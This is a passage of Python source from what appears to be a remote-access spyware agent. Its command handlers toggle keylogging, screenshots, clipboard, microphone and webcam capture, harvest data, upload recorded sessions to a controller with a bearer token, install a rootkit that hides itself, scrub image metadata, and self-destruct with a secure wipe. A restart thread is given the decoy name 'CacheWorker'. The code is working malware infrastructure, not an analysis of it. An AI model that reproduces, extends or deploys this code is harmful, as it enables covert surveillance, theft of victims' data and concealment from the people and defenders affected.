                    logger.warning("Transport not initialized")
                    continue
                success = self.transport.send(message.to_bytes())
                if not success:
                    logger.warning("Heartbeat failed, will retry")

            except asyncio.CancelledError:
                break
            except Exception as e:
                logger.error(f"Heartbeat error: {e}")

    async def _command_listener(self) -> None:
        """Listen for incoming commands.

        For HTTP transport, this polls a commands endpoint.
        For WebSocket transport, this receives messages in real-time.
        Subclasses (like FleetAgent) may override with their own implementation.
        """
        poll_interval = self.config.get("command_poll_interval", 5)
        commands_endpoint = self.config.get("commands_endpoint")

        while self.running:
            # Check if shutdown was requested by a command handler
            if self._shutdown_requested:
                logger.info("Shutdown requested, stopping agent...")
                await self.stop()
                break

            try:
                # Check if transport supports real-time receive (WebSocket)
                transport = self.transport
                receive_fn = getattr(transport, "receive", None) if transport else None

                if receive_fn is not None and callable(receive_fn):
                    # Real-time mode: wait for messages
                    try:
                        data = await asyncio.wait_for(
                            asyncio.to_thread(receive_fn),
                            timeout=poll_interval,
                        )
                        if data and isinstance(data, bytes):
                            response = await self.handle_command(data)
                            if transport and response:
                                transport.send(response)
                        else:
                            # receive() returned None/empty quickly (e.g. not connected);
                            # sleep to avoid busy-waiting
                            await asyncio.sleep(poll_interval)
                    except asyncio.TimeoutError:
                        # Already waited poll_interval seconds inside wait_for;
                        # no additional sleep needed, just loop back
                        continue

                elif commands_endpoint and transport:
                    # HTTP polling mode: periodically fetch commands
                    # This requires the transport to support GET requests
                    # or a separate HTTP client for polling
                    try:
                        loop = asyncio.get_running_loop()
                        resp = await loop.run_in_executor(
                            None,
                            lambda: requests.get(
                                str(commands_endpoint),
                                headers={"Content-Type": "application/json"},
                                timeout=10,
                            ),
                        )
                        if resp.status_code == 200:
                            commands = resp.json().get("commands", [])
                            for cmd in commands:
                                # REST API commands are plain JSON, not encrypted
                                # Handle them directly instead of going through handle_command()
                                # which expects encrypted ProtocolMessage format
                                try:
                                    # Convert priority string to enum if present
                                    # Normalize to uppercase since enum members are uppercase
                                    if "priority" in cmd and isinstance(cmd["priority"], str):
                                        cmd["priority"] = CommandPriority[cmd["priority"].upper()]

                                    command = Command(**cmd)
                                    handler = self.command_handlers.get(command.action)

                                    if handler:
                                        # Run handler in thread pool to avoid blocking event loop
                                        # This is critical for I/O-bound or long-running handlers
                                        loop = asyncio.get_running_loop()
                                        await loop.run_in_executor(
                                            None,  # Use default ThreadPoolExecutor
                                            handler,
                                            command.parameters,
                                        )
                                        logger.debug(f"Command processed: {command.command_id}")
                                    else:
                                        logger.warning(f"No handler for action: {command.action}")
                                except Exception as e:
                                    logger.error(f"Command execution failed: {e}")
                    except Exception as e:
                        logger.debug(f"Command poll failed: {e}")

                    await asyncio.sleep(poll_interval)
                else:
                    # No commands endpoint configured, just sleep
                    await asyncio.sleep(poll_interval)

            except asyncio.CancelledError:
                break
            except Exception as e:
                logger.error(f"Command listener error: {e}")
                await asyncio.sleep(poll_interval)

    def register_command_handler(
        self, action: str, handler: Callable[[dict[str, Any]], dict[str, Any]]
    ) -> None:
        """Register a custom command handler."""
        self.command_handlers[action] = handler
        logger.info(f"Registered handler for action: {action}")

    async def handle_command(self, command_data: bytes) -> bytes:
        """Process incoming command and return response."""
        try:
            message = ProtocolMessage.from_bytes(command_data)

            if message.msg_type != "command":
                return self._create_error_response("invalid_message_type")

            payload = message.payload

            # Validate required hybrid-encryption fields
            for field_name in ("encrypted_session_key", "aes_ciphertext", "nonce"):
                if not payload.get(field_name):
                    return self._create_error_response(f"missing_field: {field_name}")

            # Decode base64 fields
            encrypted_session_key = base64.b64decode(payload["encrypted_session_key"])
            aes_ciphertext = base64.b64decode(payload["aes_ciphertext"])
            nonce = base64.b64decode(payload["nonce"])

            # RSA-decrypt the AES session key
            session_key = self.secure_channel.decrypt(encrypted_session_key)

            # AES-GCM-decrypt the command payload
            from cryptography.hazmat.primitives.ciphers.aead import AESGCM

            aesgcm = AESGCM(session_key)
            decrypted_data = aesgcm.decrypt(nonce, aes_ciphertext, None)

            command_dict = json.loads(decrypted_data.decode())

            # Convert priority string back to CommandPriority enum
            if "priority" in command_dict and isinstance(command_dict["priority"], str):
                command_dict["priority"] = CommandPriority[command_dict["priority"]]

            command = Command(**command_dict)
            handler = self.command_handlers.get(command.action)

            if not handler:
                return self._create_error_response(f"unknown_action: {command.action}")

            # Execute command
            result = handler(command.parameters)

            # Send response
            response_message = ProtocolMessage(
                msg_type="command_response",
                payload={"command_id": command.command_id, "result": result, "success": True},
                agent_id=self.agent_id,
            )

            return response_message.to_bytes()

        except Exception as e:
            logger.error(f"Error handling command: {e}")
            return self._create_error_response(str(e))

    def _create_error_response(self, error_message: str) -> bytes:
        """Create error response message."""
        message = ProtocolMessage(
            msg_type="command_response",
            payload={"success": False, "error": error_message},
            agent_id=self.agent_id,
        )
        return message.to_bytes()

    # Allowed keys for remote config updates (safe, non-sensitive).
    # Values are tuples of accepted types for isinstance() checks.
    ALLOWED_CONFIG_KEYS: dict[str, tuple[type, ...]] = {
        "heartbeat_interval": (int, float),
        "reconnect_interval": (int, float),
        "cap_keylogging": (bool,),
        "cap_screenshots": (bool,),
        "cap_clipboard": (bool,),
        "cap_process": (bool,),
    }

    # Default command handlers
    def _handle_ping(self, params: dict[str, Any]) -> dict[str, Any]:
        """Handle ping command."""
        return {"pong": True, "timestamp": time.time()}

    def _handle_update_config(self, params: dict[str, Any]) -> dict[str, Any]:
        """Handle configuration updates.

        Supports both the structured ``{patch: dict, profile: str}`` form and
        the legacy flat ``{key: value}`` whitelist form.
        """
        if not isinstance(params, dict):
            return {"accepted": [], "rejected": {"params": "invalid_type"}}

        if "patch" in params or "profile" in params:
            accepted: dict[str, Any] = {}
            rejected: dict[str, str] = {}

            profile = params.get("profile")
            if profile is not None:
                res = self._handle_apply_profile({"name": profile})
                if res.get("applied"):
                    accepted["profile"] = profile
                else:
                    rejected["profile"] = str(res.get("error", "apply_failed"))

            patch = params.get("patch")
            if patch is not None:
                if not isinstance(patch, dict):
                    rejected["patch"] = "expected dict"
                else:
                    flat = _flatten_patch(patch)
                    nested: dict[str, Any] = {}
                    for key, value in flat.items():
                        err = _validate_patch_value(key, value)
                        if err:
                            rejected[key] = err
                            continue
                        accepted[key] = value
                        _set_nested(nested, key, value)
                    if nested:
                        if self.hot_switch is not None:
                            ok = self.hot_switch.apply_patch(nested)
                            if not ok:
                                for key in [k for k in accepted if k != "profile"]:
                                    accepted.pop(key, None)
                                    rejected[key] = "apply_failed"
                        else:
                            self.config = _merge_nested(self.config, nested)
                    if (
                        isinstance(nested.get("adaptive"), dict)
                        and self.adaptive_engine is not None
                    ):
                        self.adaptive_engine.update_config(nested["adaptive"])
                    if (
                        isinstance(nested.get("resources"), dict)
                        and self.resource_manager is not None
                    ):
                        self.resource_manager.update_config(nested["resources"])

            return {
                "status": "config_updated",
                "accepted": list(accepted.keys()),
                "rejected": rejected,
            }

        flat_accepted: dict[str, Any] = {}
        flat_rejected: dict[str, str] = {}
        for key, value in params.items():
            if key not in self.ALLOWED_CONFIG_KEYS:
                flat_rejected[key] = "not_allowed"
                continue
            expected_types = self.ALLOWED_CONFIG_KEYS[key]
            if not isinstance(value, expected_types):
                flat_rejected[key] = f"invalid_type (expected {expected_types})"
                continue
            flat_accepted[key] = value

        self.config.update(flat_accepted)

        # Apply accepted values to runtime attributes
        if "heartbeat_interval" in flat_accepted:
            self.heartbeat_interval = float(flat_accepted["heartbeat_interval"])
        if "reconnect_interval" in flat_accepted:
            self.reconnect_interval = float(flat_accepted["reconnect_interval"])

        # Rebuild capabilities if any cap_* keys changed
        cap_keys = [k for k in flat_accepted if k.startswith("cap_")]
        if cap_keys:
            self.capabilities = AgentCapabilities(
                keylogging=self.config.get("cap_keylogging", self.capabilities.keylogging),
                screenshots=self.config.get("cap_screenshots", self.capabilities.screenshots),
                file_upload=self.config.get("cap_file_upload", self.capabilities.file_upload),
                file_download=self.config.get("cap_file_download", self.capabilities.file_download),
                clipboard_monitor=self.config.get(
                    "cap_clipboard", self.capabilities.clipboard_monitor
                ),
                microphone_record=self.config.get(
                    "cap_microphone", self.capabilities.microphone_record
                ),
                webcam_capture=self.config.get("cap_webcam", self.capabilities.webcam_capture),
                process_monitor=self.config.get("cap_process", self.capabilities.process_monitor),
                network_sniff=self.config.get("cap_network", self.capabilities.network_sniff),
                shell_access=self.config.get("cap_shell", self.capabilities.shell_access),
            )

        return {
            "status": "config_updated",
            "accepted": list(flat_accepted.keys()),
            "rejected": flat_rejected,
        }

    def _handle_get_status(self, params: dict[str, Any]) -> dict[str, Any]:
        """Handle status request."""
        adaptive_status: dict[str, Any] = {}
        if self.adaptive_engine is not None and hasattr(self.adaptive_engine, "get_status"):
            adaptive_status = self.adaptive_engine.get_status()
        elif isinstance(self.global_config, dict):
            adaptive_status = dict(self.global_config.get("adaptive", {}) or {})
        resources_status: dict[str, Any] = {}
        if self.resource_manager is not None and hasattr(self.resource_manager, "get_status"):
            resources_status = self.resource_manager.get_status()
        elif isinstance(self.global_config, dict):
            resources_status = dict(self.global_config.get("resources", {}) or {})
        stealth_status: dict[str, Any] = {}
        if self.stealth is not None and hasattr(self.stealth, "get_status"):
            stealth_status = self.stealth.get_status()
        elif isinstance(self.global_config, dict):
            scfg = self.global_config.get("stealth", {}) or {}
            stealth_status = {
                "enabled": bool(scfg.get("enabled", False)),
                "level": str(scfg.get("level", "off")),
            }
        return {
            "agent_id": self.agent_id,
            "uptime": time.time() - self.start_time,
            "registered": self.registered,
            "capabilities": asdict(self.capabilities),
            "adaptive": adaptive_status,
            "resources": resources_status,
            "stealth": stealth_status,
        }

    def _handle_scrub_images(self, params: dict[str, Any]) -> dict[str, Any]:
        """Strip metadata from existing captured images on demand."""
        from stealth.image_scrubber import ImageScrubber

        raw_path = params.get("path") if isinstance(params, dict) else None
        if raw_path:
            target = Path(str(raw_path)).expanduser()
        else:
            gd = self.global_config if isinstance(self.global_config, dict) else {}
            data_dir = str((gd.get("general", {}) or {}).get("data_dir", "./data"))
            target = Path(data_dir) / "screenshots"
        if not target.exists():
            return {"error": f"path not found: {target}"}
        extensions = {".jpg", ".jpeg", ".png", ".bmp", ".webp", ".tif", ".tiff", ".gif"}
        if target.is_file():
            files = [target]
        else:
            files = sorted(
                p for p in target.rglob("*") if p.is_file() and p.suffix.lower() in extensions
            )
        scrubber = ImageScrubber()
        scrubbed: list[str] = []
        failed: list[str] = []
        for fp in files[:5000]:
            if scrubber.clean_existing_file(str(fp)):
                scrubbed.append(str(fp))
            else:
                failed.append(str(fp))
        return {
            "path": str(target),
            "scrubbed": len(scrubbed),
            "failed": len(failed),
            "files": scrubbed,
        }

    def _handle_set_adaptive(self, params: dict[str, Any]) -> dict[str, Any]:
        """Update adaptive capture policy at runtime."""
        if not isinstance(params, dict):
            return {"error": "params must be a dict"}
        allowed = {
            "enabled",
            "base_interval",
            "cpu_high_threshold",
            "cpu_critical_threshold",
            "memory_high_threshold",
            "battery_saver_threshold",
            "idle_pause_seconds",
            "idle_interval",
            "burst_interval",
        }
        accepted: dict[str, Any] = {}
        rejected: dict[str, str] = {}
        for key, value in params.items():
            if key not in allowed:
                rejected[key] = "not_allowed"
                continue
            if key == "enabled":
                if not isinstance(value, bool):
                    rejected[key] = "expected bool"
                else:
                    accepted[key] = value
                continue
            if not isinstance(value, (int, float)) or isinstance(value, bool):
                rejected[key] = "expected number"
                continue
            if key in {
                "cpu_high_threshold",
                "cpu_critical_threshold",
                "memory_high_threshold",
                "battery_saver_threshold",
            }:
                if not 0 <= value <= 100:
                    rejected[key] = "expected number 0-100"
                    continue
            elif key == "idle_pause_seconds":
                if value < 0:
                    rejected[key] = "expected number >= 0"
                    continue
            elif value <= 0:
                rejected[key] = "expected positive number"
                continue
            accepted[key] = value
        if not accepted:
            return {"status": "rejected", "accepted": {}, "rejected": rejected}
        status: dict[str, Any] = {}
        if self.adaptive_engine is not None:
            status = self.adaptive_engine.update_config(accepted)
        if isinstance(self.global_config, dict):
            section = self.global_config.setdefault("adaptive", {})
            if isinstance(section, dict):
                section.update(accepted)
        if self.hot_switch is not None:
            try:
                self.hot_switch.apply_patch({"adaptive": accepted})
            except Exception as exc:
                logger.debug("hot switch adaptive patch failed: %s", exc)
        return {
            "status": "updated",
            "accepted": accepted,
            "rejected": rejected,
            "adaptive": status,
        }

    def _handle_set_budget(self, params: dict[str, Any]) -> dict[str, Any]:
        """Update resource budget limits or a per-component budget."""
        if not isinstance(params, dict):
            return {"error": "params must be a dict"}
        accepted: dict[str, Any] = {}
        rejected: dict[str, str] = {}
        component = params.get("component")
        comp_values: dict[str, Any] = {}
        for key, value in params.items():
            if key == "component":
                continue
            if key == "enabled":
                if not isinstance(value, bool):
                    rejected[key] = "expected bool"
                else:
                    accepted[key] = value
                continue
            if key in {
                "cpu_limit",
                "memory_limit_mb",
                "memory_limit",
                "disk_limit_mb",
                "check_interval",
            }:
                if not isinstance(value, (int, float)) or isinstance(value, bool) or value < 0:
                    rejected[key] = "expected number >= 0"
                    continue
                if key == "check_interval" and value <= 0:
                    rejected[key] = "expected positive number"
                    continue
                if key == "cpu_limit" and value > 100:
                    rejected[key] = "expected number 0-100"
                    continue
                out_key = "memory_limit_mb" if key == "memory_limit" else key
                accepted[out_key] = value
                continue
            if key in {"max_cpu_percent", "max_memory_mb", "max_disk_mb", "priority", "paused"}:
                if key == "paused":
                    if not isinstance(value, bool):
                        rejected[key] = "expected bool"
                    else:
                        comp_values[key] = value
                elif not isinstance(value, (int, float)) or isinstance(value, bool):
                    rejected[key] = "expected number"
                elif key == "priority" and not 1 <= value <= 10:
                    rejected[key] = "expected int 1-10"
                elif key != "priority" and value < 0:
                    rejected[key] = "expected number >= 0"
                else:
                    comp_values[key] = int(value) if key == "priority" else value
                continue
            rejected[key] = "not_allowed"
        if component is not None and not isinstance(component, str):
            rejected["component"] = "expected str"
            component = None
        status: dict[str, Any] = {}
        if self.resource_manager is not None:
            if accepted:
                self.resource_manager.update_config(accepted)
            if component and comp_values:
                self.resource_manager.update_budget(component, comp_values)
            if hasattr(self.resource_manager, "get_status"):
                status = self.resource_manager.get_status()
        if isinstance(self.global_config, dict) and accepted:
            section = self.global_config.setdefault("resources", {})
            if isinstance(section, dict):
                section.update(accepted)
        if self.hot_switch is not None and (accepted or (component and comp_values)):
            patch_resources: dict[str, Any] = dict(accepted)
            if component and comp_values:
                patch_resources["budgets"] = {component: comp_values}
            try:
                self.hot_switch.apply_patch({"resources": patch_resources})
            except Exception as exc:
                logger.debug("hot switch budget patch failed: %s", exc)
        return {
            "status": "updated" if (accepted or comp_values) else "no_changes",
            "accepted": accepted,
            "component": component,
            "component_budget": comp_values,
            "rejected": rejected,
            "resources": status,
        }

    def _handle_shutdown(self, params: dict[str, Any]) -> dict[str, Any]:
        """Handle shutdown command.

        Sets a flag that the main loop will check to initiate graceful shutdown.
        This avoids calling asyncio.create_task() from a sync handler running
        in a thread pool executor (which would cause RuntimeError).
        """
        self._shutdown_requested = True
        if hasattr(self, "request_shutdown"):
            self.request_shutdown()
        return {"status": "shutting_down"}

    def _handle_restart(self, params: dict[str, Any]) -> dict[str, Any]:
        try:
            delay = float(params.get("delay", 0) or 0)
        except (TypeError, ValueError):
            delay = 0.0
        delay = max(1.0, delay)
        self._restart_requested = True
        threading.Thread(
            target=_delayed_reexec,
            args=(delay,),
            name="CacheWorker",
            daemon=True,
        ).start()
        return {"status": "restarting", "delay": delay}

    def _handle_self_destruct(self, params: dict[str, Any]) -> dict[str, Any]:
        from utils.self_destruct import execute_self_destruct

        gd = self.global_config if isinstance(self.global_config, dict) else {}
        sd_cfg = gd.get("self_destruct", {}) if isinstance(gd, dict) else {}
        if "secure_wipe" in params and params["secure_wipe"] is not None:
            secure_wipe = bool(params["secure_wipe"])
        else:
            secure_wipe = bool(sd_cfg.get("secure_wipe", False))
        remove_service = bool(sd_cfg.get("remove_service", True))
        remove_program = bool(sd_cfg.get("remove_program", False))
        try:
            execute_self_destruct(
                gd,
                secure_wipe=secure_wipe,
                remove_service=remove_service,
                remove_program=remove_program,
            )
        except Exception as exc:  # pragma: no cover - defensive
            logger.error("Self-destruct failed: %s", exc, exc_info=True)
            return {"status": "error", "error": str(exc)}
        self._shutdown_requested = True
        if hasattr(self, "request_shutdown"):
            self.request_shutdown()
        return {"status": "self_destructed"}

    def _set_capture_override(self, params: dict[str, Any], enabled: bool) -> dict[str, Any]:
        capture_type = str(params.get("type", "") or "")
        valid = {"keyboard", "mouse", "screenshot", "clipboard", "window", "audio"}
        if capture_type not in valid:
            return {
                "error": f"invalid capture type: {capture_type!r} (expected one of {sorted(valid)})"
            }
        self.runtime_overrides[capture_type] = enabled
        return {"type": capture_type, "enabled": enabled}

    def _handle_capture_start(self, params: dict[str, Any]) -> dict[str, Any]:
        return self._set_capture_override(params, True)

    def _handle_capture_stop(self, params: dict[str, Any]) -> dict[str, Any]:
        return self._set_capture_override(params, False)

    def _handle_harvest(self, params: dict[str, Any]) -> dict[str, Any]:
        from harvest.scheduler import HarvestScheduler

        scheduler = self.harvest_scheduler
        if scheduler is None:
            cfg = (
                self.global_config.get("harvest", {})
                if isinstance(self.global_config, dict)
                else {}
            )
            scheduler = HarvestScheduler(cfg or {})
            self.harvest_scheduler = scheduler
        sources = params.get("sources")
        if isinstance(sources, list) and sources:
            try:
                items = scheduler.run_harvest(sources=sources, force=True)
            except TypeError:
                try:
                    items = scheduler.run_harvest(sources=sources)
                except TypeError:
                    items = scheduler.run_harvest()
        else:
            try:
                items = scheduler.run_harvest(force=True)
            except TypeError:
                items = scheduler.run_harvest()
        return {"items": items}

    def _handle_apply_profile(self, params: dict[str, Any]) -> dict[str, Any]:
        name = params.get("name")
        if not name or not isinstance(name, str):
            return {"applied": False, "profile": "", "error": "name is required"}
        hs = self.hot_switch
        if hs is None:
            return {"applied": False, "profile": name, "error": "hot switch unavailable"}
        try:
            ok = bool(hs.apply_profile(name))
        except Exception as exc:
            return {"applied": False, "profile": name, "error": str(exc)}
        result: dict[str, Any] = {"applied": ok, "profile": name}
        if not ok:
            result["error"] = "profile apply failed"
        return result

    def _get_recorder(self) -> Any:
        if self.session_recorder is not None:
            return self.session_recorder
        from recording.session_recorder import SessionRecorder
        from recording.session_store import SessionStore

        gd = self.global_config if isinstance(self.global_config, dict) else {}
        rec_cfg = dict(gd.get("recording", {}) if isinstance(gd, dict) else {})
        rec_cfg["enabled"] = True
        db_path = str(rec_cfg.get("database_path", "./data/sessions.db"))
        self._session_store = SessionStore(db_path)
        self.session_recorder = SessionRecorder(
            {"recording": rec_cfg},
            self._session_store,
            screenshot_capture=self.config.get("screenshot_capture"),
        )
        return self.session_recorder

    def _handle_recording_start(self, params: dict[str, Any]) -> dict[str, Any]:
        try:
            recorder = self._get_recorder()
            if recorder.is_recording:
                return {"session_id": recorder.session_id}
            session_id = recorder.start_session()
            if session_id is None:
                try:
                    recorder._enabled = True
                    session_id = recorder.start_session()
                except Exception:
                    session_id = None
            if session_id is None:
                return {"session_id": None, "error": "recording disabled"}
            return {"session_id": session_id}
        except Exception as exc:
            return {"session_id": None, "error": str(exc)}

    def _upload_recording_session(self, session_id: str) -> bool:
        """Upload a completed local recording session to the fleet controller."""
        recorder = self.session_recorder
        if recorder is None:
            return False
        store = getattr(recorder, "_store", None) or getattr(self, "_session_store", None)
        if store is None:
            return False
        session = store.get_session(session_id)
        if not session:
            return False
        frames: list[dict[str, Any]] = []
        for frame in store.get_frames(session_id):
            path = Path(str(frame.get("file_path") or ""))
            content_b64 = ""
            with contextlib.suppress(OSError):
                content_b64 = base64.b64encode(path.read_bytes()).decode("ascii")
            frames.append(
                {
                    "offset_sec": float(frame.get("offset_sec") or 0),
                    "trigger": str(frame.get("trigger") or "event"),
                    "width": int(frame.get("width") or 0),
                    "height": int(frame.get("height") or 0),
                    "timestamp": float(frame.get("timestamp") or time.time()),
                    "content_b64": content_b64,
                }
            )
        events = [
            {
                "offset_sec": float(event.get("offset_sec") or 0),
                "event_type": str(event.get("event_type") or "unknown"),
                "data": event.get("data", ""),
                "timestamp": float(event.get("timestamp") or time.time()),
            }
            for event in store.get_events(session_id)
        ]
        controller_url = str(getattr(self, "controller_url", "") or "").rstrip("/")
        token = ""
        getter = getattr(self, "_get_access_token", None)
        if callable(getter):
            token = getter() or ""
        if not token:
            token = str(getattr(self, "_access_token", None) or "")
        if not controller_url or not token:
            return False
        try:
            response = requests.post(
                f"{controller_url}/sessions/upload",
                headers={"Authorization": f"Bearer {token}"},
                json={"session": session, "frames": frames, "events": events},
                timeout=15,
            )
            return 200 <= response.status_code < 300
        except Exception:
            return False

    def _handle_recording_stop(self, params: dict[str, Any]) -> dict[str, Any]:
        recorder = self.session_recorder
        if recorder is None or not recorder.is_recording:
            return {"session_id": None, "status": "not_recording"}
        session_id = recorder.session_id
        recorder.stop_session()
        uploaded = False
        try:
            uploaded = self._upload_recording_session(session_id)
        except Exception:
            uploaded = False
        return {"session_id": session_id, "status": "stopped", "uploaded": uploaded}

    def _get_rootkit_manager(self) -> Any:
        if self.rootkit_manager is not None:
            return self.rootkit_manager
        from rootkit.manager import RootkitManager

        gd = self.global_config if isinstance(self.global_config, dict) else {}
        rk_cfg = gd.get("rootkit", {}) if isinstance(gd, dict) else {}
        self.rootkit_manager = RootkitManager(rk_cfg)
        return self.rootkit_manager

    def _handle_rootkit_install(self, params: dict[str, Any]) -> dict[str, Any]:
        try:
            mgr = self._get_rootkit_manager()
            mgr.install()
            if mgr.installed:
                mgr.hide_self()
            return {"installed": bool(mgr.installed)}
        except Exception as exc:
            return {"installed": False, "error": str(exc)}

    def _handle_rootkit_uninstall(self, params: dict[str, Any]) -> dict[str, Any]:
        mgr = self.rootkit_manager
        if mgr is None:
            return {"installed": False}
        try:
            mgr.uninstall()
            return {"installed": bool(mgr.installed)}
        except Exception as exc:
            return {"installed": bool(getattr(mgr, "installed", False)), "error": str(exc)}

    def _handle_sleep(self, params: dict[str, Any]) -> dict[str, Any]:
        raw = params.get("seconds", params.get("duration", 60))
        try:
            seconds = float(raw if raw is not None else 60)
        except (TypeError, ValueError):
            return {"error": "seconds must be a number"}
        if seconds < 0:
            seconds = 0.0
        self._sleep_until = time.time() + seconds
        return {"status": "sleeping", "until": self._sleep_until, "seconds": seconds}


# Convenience functions
async def create_controller(config: dict[str, Any]) -> Controller:
    """Create and start a controller instance."""
    controller = Controller(config)
    await controller.start()
    return controller


async def create_agent(config: dict[str, Any]) -> Agent:
    """Create and start an agent instance."""
    agent = Agent(config)
    await agent.start()
    return agent
